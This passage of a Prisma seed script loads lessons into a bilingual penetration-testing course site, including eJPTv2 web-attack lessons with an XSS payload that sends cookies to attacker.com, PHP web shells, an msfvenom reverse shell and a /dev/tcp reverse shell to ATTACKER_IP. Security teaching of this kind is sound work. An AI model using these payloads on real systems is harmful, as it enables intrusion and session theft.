                { type: 'code', code: '# Gobuster - Directory brute forcing\ngobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt -t 50\n\n# Gobuster with extensions\ngobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt -x php,html,txt,bak -t 50\n\n# Nikto - Web vulnerability scanner\nnikto -h http://target.com', language: 'bash', order: 2 },
                { type: 'info', content: 'In the eJPTv2 exam, directory enumeration often reveals admin panels, backup files, and configuration files that can be exploited.', order: 3 },
              ],
            },
          ],
        },
        {
          courseId: ejptCourse.id,
          title: 'Vulnerability Assessment',
          titleAr: 'تقييم الثغرات',
          description: 'Identifying and analyzing vulnerabilities in systems',
          descriptionAr: 'تحديد وتحليل الثغرات في الأنظمة',
          order: 2,
          lessons: [
            {
              title: 'Understanding Vulnerability Scanning',
              titleAr: 'فهم مسح الثغرات',
              description: 'Automated and manual vulnerability identification',
              descriptionAr: 'تحديد الثغرات تلقائياً ويدوياً',
              duration: '10:00',
              order: 0,
              content: [
                { type: 'heading', heading: 'H2', content: 'Vulnerability Assessment Process', order: 0 },
                { type: 'text', content: 'Vulnerability assessment is the systematic process of identifying security weaknesses in a system. This is different from penetration testing - vulnerability assessment identifies potential issues while penetration testing actually exploits them.', order: 1 },
                { type: 'heading', heading: 'H3', content: 'Common Vulnerability Categories', order: 2 },
                { type: 'code', code: '# 1. Network Vulnerabilities\n#    - Open ports with vulnerable services\n#    - Weak credentials\n#    - Unpatched software\n\n# 2. Web Application Vulnerabilities\n#    - SQL Injection, XSS, CSRF\n#    - File upload vulnerabilities\n#    - Authentication/Authorization flaws\n\n# 3. System Vulnerabilities\n#    - Misconfigurations\n#    - SUID binaries\n#    - Weak file permissions', language: 'python', order: 3 },
                { type: 'info', content: 'In the eJPTv2 exam, you will often find that Nmap scripts reveal vulnerabilities. Always run Nmap with default scripts (-sC) to automatically detect common vulnerabilities.', order: 4 },
              ],
            },
            {
              title: 'Nessus & OpenVAS Fundamentals',
              titleAr: 'أساسيات Nessus و OpenVAS',
              description: 'Using vulnerability scanners for automated assessment',
              descriptionAr: 'استخدام ماسحات الثغرات للتقييم التلقائي',
              duration: '14:00',
              order: 1,
              content: [
                { type: 'heading', heading: 'H2', content: 'Automated Vulnerability Scanners', order: 0 },
                { type: 'text', content: 'While manual testing is crucial, automated vulnerability scanners can quickly identify known vulnerabilities across large networks. Two popular open-source options are Nessus (free for home use) and OpenVAS.', order: 1 },
                { type: 'code', code: '# Nmap scripts as a lightweight alternative\nnmap --script vuln 192.168.1.0/24\nnmap --script http-vuln* 192.168.1.100', language: 'bash', order: 2 },
                { type: 'quote', content: 'Vulnerability scanners find known vulnerabilities but may miss business logic flaws and custom vulnerabilities. Always combine automated scanning with manual testing.', order: 3 },
              ],
            },
          ],
        },
        {
          courseId: ejptCourse.id,
          title: 'Web Application Attacks',
          titleAr: 'هجمات تطبيقات الويب',
          description: 'Exploiting common web application vulnerabilities',
          descriptionAr: 'استغلال ثغرات تطبيقات الويب الشائعة',
          order: 3,
          lessons: [
            {
              title: 'SQL Injection Attacks',
              titleAr: 'هجمات حقن SQL باستخدام SQLMap على DVWA',
              description: 'Comprehensive practical guide to SQL Injection with SQLMap on DVWA (Low, Medium, High), tamper scripts, troubleshooting, and prevention.',
              descriptionAr: 'دليل عملي شامل حول ثغرة SQL Injection وأداة SQLMap على بيئة DVWA (المستويات Low و Medium و High)، مع سكربتات Tamper وسيناريوهات عملية وطرق الحماية.',
              duration: '45:00',
              order: 0,
              content: sqliLessonContent,
            },
            {
              title: 'Cross-Site Scripting (XSS)',
              titleAr: 'البرمجة عبر المواقع (XSS)',
              description: 'Exploiting XSS vulnerabilities for session hijacking',
              descriptionAr: 'استغلال ثغرات XSS لاختطاف الجلسات',
              duration: '16:30',
              order: 1,
              content: [
                { type: 'heading', heading: 'H2', content: 'Understanding XSS', order: 0 },
                { type: 'text', content: 'Cross-Site Scripting (XSS) is a vulnerability that allows attackers to inject malicious JavaScript into web pages viewed by other users.', order: 1 },
                { type: 'code', code: '<!-- Reflected XSS Payload -->\n<script>alert(\'XSS Detected!\')</script>\n<script>document.location=\'http://attacker.com/steal?cookie=\'+document.cookie</script>\n\n<!-- Stored XSS Payload -->\n<img src=x onerror="alert(document.domain)">', language: 'html', order: 2 },
                { type: 'info', content: 'In the eJPTv2 exam, XSS is commonly found in search boxes, comment forms, and URL parameters.', order: 3 },
              ],
            },
            {
              title: 'File Upload & Command Injection',
              titleAr: 'رفع الملفات وحقن الأوامر',
              description: 'Exploiting file upload vulnerabilities and OS command injection',
              descriptionAr: 'استغلال ثغرات رفع الملفات وحقن أوامر نظام التشغيل',
              duration: '20:00',
              order: 2,
              content: [
                { type: 'heading', heading: 'H2', content: 'File Upload Vulnerabilities', order: 0 },
                { type: 'text', content: 'File upload vulnerabilities occur when a web application allows users to upload files without proper validation. An attacker can upload a web shell and gain remote code execution.', order: 1 },
                { type: 'code', code: '# PHP Web Shell (simple)\n<?php system($_GET[\'cmd\']); ?>\n\n# PHP Web Shell (one-liner)\n<?php echo shell_exec($_GET[\'cmd\']); ?>\n\n# Create a PHP reverse shell\nmsfvenom -p php/reverse_php LHOST=attacker_ip LPORT=4444 -f raw > shell.php', language: 'php', order: 2 },
                { type: 'heading', heading: 'H3', content: 'Command Injection', order: 3 },
                { type: 'code', code: '# Basic command injection\n; whoami\n| whoami\n&& whoami\n\n# Reverse shell via command injection\n; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1', language: 'bash', order: 4 },
              ],
            },
          ],
        },
      ]

      for (const mod of ejptModules) {
        const { lessons: modLessons, ...moduleData } = mod
        const createdModule = await prisma.courseModule.create({ data: moduleData })

        for (const lesson of modLessons) {
          const { content: lessonContent, ...lessonData } = lesson
          const createdLesson = await prisma.lesson.create({
            data: { ...lessonData, moduleId: createdModule.id },
          })

          for (const block of lessonContent) {
            await prisma.lessonContent.create({
              data: { ...block, lessonId: createdLesson.id },
            })
          }
        }
      }

      console.log('  - Created eJPTv2 structure with modules, lessons, and content')
    } else {
      console.log('  - eJPTv2 already has modules, skipped')
    }
  } else {
    console.log('  - eJPTv2 course not found, skipped module creation')
  }

  // ============================================
  // COURSE MODULES, LESSONS, CONTENT (Introduction to Networks)
  // ============================================
  console.log('📝 Checking Introduction to Networks course structure...')
  const introNetCourse = await prisma.course.findFirst({ where: { title: 'Introduction to Networks' } })

  if (introNetCourse) {
    const existingNetModules = await prisma.courseModule.findMany({ where: { courseId: introNetCourse.id } })

    if (existingNetModules.length === 0) {
      const introNetModules = [
        {
          courseId: introNetCourse.id,
          title: 'Networking Fundamentals',
          titleAr: 'أساسيات الشبكات',
          description: 'Core concepts, devices, addressing, and the OSI model',
          descriptionAr: 'المفاهيم الأساسية، الأجهزة، العنونة، ونموذج OSI',
          order: 0,
          lessons: [
            {
              title: 'What is a Computer Network & Its Types',
              titleAr: 'ما هي الشبكة وأنواعها الأساسية',
              description: 'Learn what computer networks are, key devices like routers and switches, and common types (LAN, WAN, MAN, PAN).',
              descriptionAr: 'تعرّف على مفهوم شبكات الحاسوب، والأجهزة الأساسية مثل الراوتر والسويتش، وأنواع الشبكات الشائعة (LAN, WAN, MAN, PAN).',
              duration: '12:00',
              order: 0,
              content: [
                { type: 'heading', heading: 'H2', content: 'ما هي شبكة الحاسوب؟ (What is a Network?)', order: 0 },
                { type: 'text', content: 'شبكة الحاسوب هي مجموعة من جهازين أو أكثر متصلين ببعضهم البعض عبر كابلات أو لاسلكياً (Wi-Fi) بهدف تبادل البيانات ومشاركة الموارد مثل الملفات والطابعات والإنترنت.', order: 1 },
                { type: 'heading', heading: 'H3', content: 'الأنواع الأساسية للشبكات', order: 2 },
                { type: 'code', code: 'PAN (Personal Area Network) : شبكة شخصية مثل البلوتوث بين الهاتف والسماعة\nLAN (Local Area Network)    : شبكة محلية داخل منزل أو مكتب أو مختبر\nMAN (Metropolitan Area)     : شبكة تغطي مدينة أو حرماً جامعياً كبيراً\nWAN (Wide Area Network)     : شبكة واسعة تربط مدناً ودولاً (مثل الإنترنت)', language: 'text', order: 3 },
                { type: 'heading', heading: 'H3', content: 'أهم أجهزة الشبكة', order: 4 },
                { type: 'text', content: '• الموزّع (Switch): يربط الأجهزة داخل نفس الشبكة المحلية (LAN) ويوجّه البيانات باستخدام عنوان MAC.\n• الموجّه (Router): يربط بين شبكات مختلفة (مثلاً شبكتك المنزلية بالإنترنت) ويوجّه البيانات باستخدام عنوان IP.\n• نقطة الوصول (Access Point): تسمح للأجهزة اللاسلكية بالاتصال بالشبكة.\n• جدار الحماية (Firewall): يراقب حركة البيانات ويسمح أو يمنع الاتصال حسب قواعد الأمان.', order: 5 },
                { type: 'info', content: 'نصيحة للأمن السيبراني: فهم الفرق بين Switch و Router هو الخطوة الأولى قبل تعلم الفحص بـ Nmap أو تحليل الحزم بـ Wireshark.', order: 6 },
              ],
            },
            {
              title: 'IP Addressing, MAC Addresses & OSI Model',
              titleAr: 'عناوين IP و MAC ونموذج OSI',
              description: 'Understand IPv4 vs MAC addresses, the 7 layers of the OSI model, and essential diagnostic commands.',
              descriptionAr: 'افهم الفرق بين عناوين IP و MAC، وطبقات نموذج OSI السبع، وأهم أوامر فحص الشبكة العملية.',
              duration: '15:00',
              order: 1,
              content: [
                { type: 'heading', heading: 'H2', content: 'الفرق بين عنوان IP وعنوان MAC', order: 0 },
                { type: 'text', content: 'عنوان MAC هو عنوان فيزيائي ثابت ومرتبط ببطاقة الشبكة، بينما عنوان IP هو عنوان منطقي يمكن تغييره لتحديد موقع الجهاز داخل الشبكة والوصول إليه عبر الإنترنت.', order: 1 },
                { type: 'code', code: '# أمثلة عناوين IPv4 الخاصة (Private IP Ranges)\n10.0.0.0    - 10.255.255.255\n172.16.0.0  - 172.31.255.255\n192.168.0.0 - 192.168.255.255\n\n# مثال عنوان MAC\n00:1A:2B:3C:4D:5E', language: 'text', order: 2 },
                { type: 'heading', heading: 'H3', content: 'طبقات نموذج OSI السبع', order: 3 },
                { type: 'code', code: '7. Application  : HTTP, HTTPS, DNS, FTP, SSH\n6. Presentation : Encryption (TLS/SSL), Compression\n5. Session      : Managing communication sessions\n4. Transport    : TCP (reliable) & UDP (fast), Ports\n3. Network      : IP addresses & Routing\n2. Data Link    : MAC addresses & Switches\n1. Physical     : Cables, Wi-Fi signals, Bits (0s & 1s)', language: 'text', order: 4 },
                { type: 'heading', heading: 'H3', content: 'أوامر عملية أولية لفحص الشبكة', order: 5 },
                { type: 'code', code: '# معرفة عنوان IP للجهاز\nipconfig          # Windows\nip a              # Linux\n\n# اختبار الاتصال بجهاز أو موقع\nping 8.8.8.8\n\n# تتبع مسار الحزم\ntracert google.com      # Windows\ntraceroute google.com   # Linux\n\n# الاستعلام عن DNS\nnslookup google.com', language: 'bash', order: 6 },
                { type: 'info', content: 'جرّب تنفيذ هذه الأوامر الآن على جهازك (Command Prompt أو Terminal) لترى عنوان IP المحلي الخاص بك ومسار اتصالك بالإنترنت.', order: 7 },
              ],
            },
          ],
        },
      ]

      for (const mod of introNetModules) {
        const { lessons: modLessons, ...moduleData } = mod
        const createdModule = await prisma.courseModule.create({ data: moduleData })

        for (const lesson of modLessons) {
          const { content: lessonContent, ...lessonData } = lesson
          const createdLesson = await prisma.lesson.create({
            data: { ...lessonData, moduleId: createdModule.id },
          })

          for (const block of lessonContent) {
            await prisma.lessonContent.create({
              data: { ...block, lessonId: createdLesson.id },
            })
          }
        }
      }

      console.log('  - Created Introduction to Networks structure with 1 module and 2 lessons')
    } else {
      console.log('  - Introduction to Networks already has modules, skipped')
    }
  } else {
    console.log('  - Introduction to Networks course not found, skipped module creation')
  }

  // ============================================
  // SYNC SQL INJECTION LESSON (updates existing lesson once)
  // ============================================
  console.log('📝 Checking SQL Injection Attacks lesson content...')
  const sqliLesson = await prisma.lesson.findFirst({
    where: { title: 'SQL Injection Attacks' },
    include: { content: true },
  })
  if (sqliLesson) {
    const hasRawBackticks = sqliLesson.content.some(
      (b) => b.type !== 'code' && (b.content || '').includes('`')
    )
    const alreadyUpdated =
      !hasRawBackticks &&
      sqliLesson.content.some((b) => (b.content || '').includes(SQLI_LESSON_MARKER)) &&
      sqliLesson.content.some((b) => b.type === 'deepdive') &&
      sqliLesson.content.some((b) => b.type === 'table')
    if (!alreadyUpdated) {
      await prisma.lesson.update({
        where: { id: sqliLesson.id },
        data: {
          titleAr: 'هجمات حقن SQL باستخدام SQLMap على DVWA',
          description:
            'Comprehensive practical guide to SQL Injection with SQLMap on DVWA (Low, Medium, High), tamper scripts, troubleshooting, and prevention.',
          descriptionAr:
            'دليل عملي شامل حول ثغرة SQL Injection وأداة SQLMap على بيئة DVWA (المستويات Low و Medium و High)، مع سكربتات Tamper وسيناريوهات عملية وطرق الحماية.',
          duration: '45:00',
        },
      })
      await prisma.lessonContent.deleteMany({ where: { lessonId: sqliLesson.id } })
      for (const block of sqliLessonContent) {
        await prisma.lessonContent.create({
          data: { ...block, lessonId: sqliLesson.id },
        })
      }
      console.log(`  - Updated SQL Injection Attacks lesson (${sqliLessonContent.length} blocks)`)
    } else {
      console.log('  - SQL Injection Attacks already updated, skipped')
    }
  } else {
    console.log('  - SQL Injection Attacks lesson not found, skipped')
  }

  // ============================================
  // COURSE MODULES, LESSONS, CONTENT (CPTS)
  // ============================================
  console.log('📝 Checking CPTS course structure...')
  const cptsCourse = await prisma.course.findFirst({
    where: { title: 'CPTS - Certified Penetration Testing Specialist' },
  })

  if (cptsCourse) {
    const existingCptsModules = await prisma.courseModule.findMany({
      where: { courseId: cptsCourse.id },
    })

    if (existingCptsModules.length === 0) {
      const cptsModule = await prisma.courseModule.create({
        data: {
          courseId: cptsCourse.id,
          title: 'Engagement & Information Gathering',
          titleAr: 'الاتفاقيات وجمع المعلومات',
          description:
            'Legal agreements, compliance, rules of engagement, and passive/active information gathering methodologies.',
          descriptionAr:
            'الاتفاقيات القانونية والامتثال وقواعد الاشتباك، ثم منهجية جمع المعلومات (Information Gathering).',
          order: 0,
        },
      })

      const lesson1 = await prisma.lesson.create({
        data: {
          moduleId: cptsModule.id,
          title: 'Introduction to Agreements & Compliance',
          titleAr: 'مقدمة في الاتفاقيات والامتثالات',
          description:
            'Understanding penetration testing authorization, NDA, MSA, SoW, Rules of Engagement (RoE), and compliance frameworks.',
          descriptionAr:
            'فهم الأساس القانوني لاختبار الاختراق: اتفاقية عدم الإفصاح (NDA)، نطاق العمل (SoW)، قواعد الاشتباك (RoE)، وأهم معايير الامتثال.',
          duration: '20:00',
          order: 0,
        },
      })
      for (const block of cptsAgreementsLessonContent) {
        await prisma.lessonContent.create({
          data: { ...block, lessonId: lesson1.id },
        })
      }

      const lesson2 = await prisma.lesson.create({
        data: {
          moduleId: cptsModule.id,
          title: 'Information Gathering & OSINT',
          titleAr: 'جمع المعلومات والاستطلاع (Information Gathering)',
          description:
            'Practical lecture covering Email OSINT, OSRFramework, ddgr, Shodan, Wayback Machine, SpiderFoot, theHarvester, DNS & Zone Transfer, ZoomEye, Google Dorks, exposed consoles, and defensive hardening.',
          descriptionAr:
            'محاضرة عملية شاملة في جمع المعلومات: Email OSINT، أداة OSRFramework، دليل ddgr التفاعلي، Shodan، Wayback Machine، SpiderFoot، theHarvester، DNS و Zone Transfer، ZoomEye، Google Dorks، والخلاصة الدفاعية وتوثيق النتائج.',
          duration: '50:00',
          order: 1,
        },
      })
      for (const block of cptsInfoGatheringLessonContent) {
        await prisma.lessonContent.create({
          data: { ...block, lessonId: lesson2.id },
        })
      }

      console.log('  - Created CPTS module with 2 lessons')
    } else {
      console.log('  - CPTS already has modules, skipped')
    }
  } else {
    console.log('  - CPTS course not found, skipped module creation')
  }

  // ============================================
  // SITE SETTINGS - upsert (preserves existing values)
  // ============================================
  console.log('📝 Upserting site settings...')
  const settings = [
    { key: 'profileImageUrl', value: '/profile.png' },
    { key: 'telegramUrl', value: 'https://t.me/Quiz_Yourself_Alhaidri33' },
    { key: 'linkedinUrl', value: '' },
    { key: 'githubUrl', value: '' },
    { key: 'badges', value: 'Offensive,#eJPTv2,#CPTS,#AI,#Self Dev' },
    { key: 'aboutSkills', value: 'Network Security,Web Application Testing,Active Directory Attacks,Python,JavaScript,Bash Scripting,Nmap,Metasploit,Burp Suite,SQLMap,Gobuster,Linux,Windows,Kali Linux' },
    { key: 'aboutTools', value: 'Burp Suite,Nmap,Metasploit,SQLMap,Gobuster,Nikto,Hashcat,John,Hydra,BloodHound,Impacket,Chisel,Ligolo,Python,Bash,PowerShell' },
  ]
  for (const s of settings) {
    await prisma.siteSettings.upsert({
      where: { key: s.key },
      update: {}, // do NOT overwrite — preserve user's manual edits
      create: s,
    })
  }

  // ============================================
  // VISITOR COUNTER - only create if none exists
  // ============================================
  console.log('📝 Checking visitor counter...')
  const existingCounter = await prisma.visitorCounter.findFirst()
  if (!existingCounter) {
    await prisma.visitorCounter.create({
      data: { count: 235 },
    })
    console.log('  - Visitor counter created (count: 235)')
  } else {
    console.log('  - Visitor counter already exists, skipped')
  }

  console.log('✅ Smart seeding complete!')
  console.log(`  - ${writeupsCreated}/${writeUps.length} writeups created`)
  console.log(`  - ${coursesCreated}/${courses.length} courses created`)
  console.log(`  - ${certsCreated}/${certifications.length} certifications created`)
  console.log(`  - ${projectsCreated}/${projects.length} projects created`)
  console.log('  - Admin user: checked')
  console.log('  - eJPTv2 course structure: checked')
  console.log(`  - ${settings.length} site settings: upserted (preserved existing)`)
  console.log('  - Visitor counter: checked')
}

main()
  .catch((e) => {
    console.error('❌ Seed failed:', e)
    process.exit(1)
  })
  .finally(async () => {
    await prisma.$disconnect()
  })
